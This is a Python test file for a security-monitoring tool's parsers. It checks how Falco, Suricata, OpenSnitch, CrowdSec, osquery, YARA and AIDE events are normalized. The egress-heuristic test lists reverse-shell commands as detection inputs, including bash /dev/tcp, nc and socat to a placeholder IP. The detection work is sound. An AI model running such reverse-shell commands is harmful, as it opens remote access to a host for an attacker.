import json

from app import parsers

FALCO = {
    "time": "2026-12-27T10:00:00Z",
    "rule": "Terminal shell in container",
    "priority": "Notice",
    "output": "10:00:00: Notice Terminal shell in container (user=root container=x)",
    "output_fields": {"fd.name": "/tmp/x", "proc.cmdline": "bash", "user.name": "root"},
    "tags": ["container", "shell"],
}


def test_falco_normalized():
    ev = parsers.normalize_falco(json.dumps(FALCO))
    assert ev["source"] == "falco"
    assert ev["severity"] == "low"
    assert ev["rule_id"] == "falco:Terminal shell in container"
    assert ev["entity"] == "/tmp/x"
    assert ev["ts"] == "2026-12-27T10:00:00+00:00"
    assert ev["fp"]


def test_falco_priority_mapping():
    for prio, exp in [("Critical", "critical"), ("Error", "high"), ("Warning", "medium"), ("Debug", "info")]:
        ev = parsers.normalize_falco(json.dumps({**FALCO, "priority": prio}))
        assert ev["severity"] == exp


def test_falco_garbage_returns_none():
    assert parsers.normalize_falco("not json") is None
    assert parsers.normalize_falco("{") is None
    assert parsers.normalize_falco('{"foo": 1}') is None
    assert parsers.normalize_falco('[]') is None
    assert parsers.normalize_falco(None) is None


def test_falco_dedupe_fp_stable_and_distinct():
    a = parsers.normalize_falco(json.dumps(FALCO))
    b = parsers.normalize_falco(json.dumps(FALCO))
    assert a["fp"] == b["fp"]
    c = parsers.normalize_falco(json.dumps({**FALCO, "rule": "Another rule"}))
    assert a["fp"] != c["fp"]


SURICATA = {
    "timestamp": "2026-12-27T10:01:02.123456+0000",
    "event_type": "alert",
    "src_ip": "203.0.113.5", "src_port": 4444,
    "dest_ip": "192.168.1.70", "dest_port": 22,
    "proto": "TCP",
    "alert": {"signature_id": 2001219, "signature": "ET SCAN Potential SSH Scan", "category": "Attempted Information Leak", "severity": 2, "action": "allowed"},
}


def test_suricata_alert_normalized():
    ev = parsers.normalize_suricata(json.dumps(SURICATA))
    assert ev["source"] == "suricata"
    assert ev["severity"] == "medium"
    assert ev["rule_id"] == "suricata:2001219"
    assert ev["title"] == "ET SCAN Potential SSH Scan"
    assert "203.0.113.5:4444" in ev["entity"]


def test_suricata_non_alert_ignored():
    assert parsers.normalize_suricata(json.dumps({**SURICATA, "event_type": "flow"})) is None
    assert parsers.normalize_suricata("garbage") is None


def test_suricata_severity_map():
    for s, exp in [(1, "high"), (2, "medium"), (3, "low")]:
        ev = parsers.normalize_suricata(json.dumps({**SURICATA, "alert": {**SURICATA["alert"], "severity": s}}))
        assert ev["severity"] == exp


def test_opensnitch_json_and_text():
    ev = parsers.normalize_opensnitch(json.dumps({"process": "/usr/bin/curl", "dstHost": "example.com", "dstPort": 443, "action": "allow"}))
    assert ev["source"] == "opensnitch" and ev["severity"] == "info"
    assert "curl" in ev["entity"]
    ev2 = parsers.normalize_opensnitch("2026-12-27 connection action=deny process=python3 host=1.2.3.4")
    assert ev2["severity"] == "high"
    assert parsers.normalize_opensnitch("random log line without connection") is None


def test_crowdsec_decision_fp_stable():
    d = {"id": 7, "type": "ban", "scope": "Ip", "value": "198.51.100.9", "duration": "3h", "until": "2026-12-27T13:00:00Z", "scenario": "crowdsecurity/ssh-bf", "origin": "crowdsec", "simulated": False}
    a = parsers.normalize_crowdsec_decision(d)
    b = parsers.normalize_crowdsec_decision(dict(d))
    assert a["fp"] == b["fp"]
    assert a["entity"] == "198.51.100.9"
    assert "ssh-bf" in a["rule_id"]
    assert parsers.normalize_crowdsec_decision({"type": "ban"}) is None


def test_osquery_outbound():
    row = {"pid": "99", "name": "bash", "cmdline": "bash -i", "remote_address": "203.0.113.9", "remote_port": 4444}
    ev = parsers.normalize_osquery_outbound(row, suspicious=True)
    assert ev["severity"] == "high"
    assert ev["rule_id"] == "osquery:outbound_suspicious"
    ev2 = parsers.normalize_osquery_outbound({**row, "name": "firefox"}, suspicious=False)
    assert ev2["severity"] == "low"
    assert parsers.normalize_osquery_outbound({}, suspicious=False) is None


def test_yara_and_aide():
    ev = parsers.normalize_yara_hit({"rule": {"identifier": "TestRule"}}, "/tmp/evil.bin")
    assert ev["rule_id"] == "yara:TestRule" and ev["entity"] == "/tmp/evil.bin"
    assert parsers.normalize_aide_report("/x", "no diff") is None
    ev2 = parsers.normalize_aide_report("/x", "added: /etc/evil.conf")
    assert ev2["source"] == "aide" and ev2["severity"] == "medium"


def test_egress_heuristic_requires_indicator():
    # normal developer activity is not suspicious
    assert parsers.is_suspicious_egress("python3", "/usr/bin/python3 /home/x/tool.py --serve") is False
    assert parsers.is_suspicious_egress("bash", "/bin/bash") is False
    assert parsers.is_suspicious_egress("curl", "/usr/bin/curl https://example.com/x") is False
    assert parsers.is_suspicious_egress("firefox", "firefox") is False
    assert parsers.is_suspicious_egress("bash", "") is False
    # reverse-shell indicators are
    assert parsers.is_suspicious_egress("python3", "python3 -c 'import socket'") is True
    assert parsers.is_suspicious_egress("bash", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1") is True
    assert parsers.is_suspicious_egress("sh", "sh /tmp/.x") is True
    assert parsers.is_suspicious_egress("nc", "nc 1.2.3.4 4444") is True
    assert parsers.is_suspicious_egress("socat", "socat tcp:1.2.3.4:4444") is True


def test_aide_019_report_parsing():
    clean = "AIDE found NO differences between database and filesystem. Looks okay!!\n"
    assert parsers.aide_diff_entries(clean) == []
    assert parsers.aide_report_has_diff(clean) is False
    diff = (
        "AIDE found differences between database and filesystem!!\n"
        "Start timestamp: 2026-12-27 12:00:00 -0500 (AIDE 0.19.1)\n"
        "\nSummary:\n  Total number of entries:\t5\n\n"
        "---------------------------------------------------\n"
        "Added entries:\n"
        " f++++++++++++++++++: /etc/new.conf\n"
        "Removed entries:\n"
        " f------------------: /etc/old.conf\n"
        "Changed entries:\n"
        " f = ... . ..H.     : /etc/passwd\n"
        " d > ... . .. .     : /etc/ssh\n"
    )
    entries = parsers.aide_diff_entries(diff)
    assert "f++++++++++++++++++: /etc/new.conf" in entries
    assert "f------------------: /etc/old.conf" in entries
    assert any(e.endswith(": /etc/passwd") for e in entries)
    assert parsers.aide_report_has_diff(diff) is True
    ev = parsers.normalize_aide_report("/x", "\n".join(entries))
    assert ev is not None and ev["source"] == "aide"
    assert "f++++++++++++++++++: /etc/new.conf" in ev["summary"]


def test_update_event_normalization():
    u = {"tool": "falco", "label": "Falco", "package": "falco", "installed": "0.45.2",
         "candidate": "0.46.0", "security": False}
    ev = parsers.normalize_update_available(u)
    assert ev["source"] == "updates" and ev["rule_id"] == "updates:available"
    assert ev["severity"] == "low" and "0.46.0" in ev["title"]
    sec = parsers.normalize_update_available({**u, "security": True})
    assert sec["severity"] == "medium"
    assert parsers.normalize_update_available({"package": "falco"}) is None

    ch = parsers.normalize_update_version_change({"label": "Suricata", "package": "suricata", "from": "7.0.10", "to": "7.0.11"})
    assert ch["rule_id"] == "updates:version_changed" and ch["severity"] == "medium"
    assert parsers.normalize_update_version_change({"package": "suricata", "from": "1"}) is None

    fail = parsers.normalize_update_check_failed("boom", "2026-12-27")
    fail2 = parsers.normalize_update_check_failed("boom", "2026-12-27")
    assert fail["rule_id"] == "updates:check_failed" and fail["fp"] == fail2["fp"]
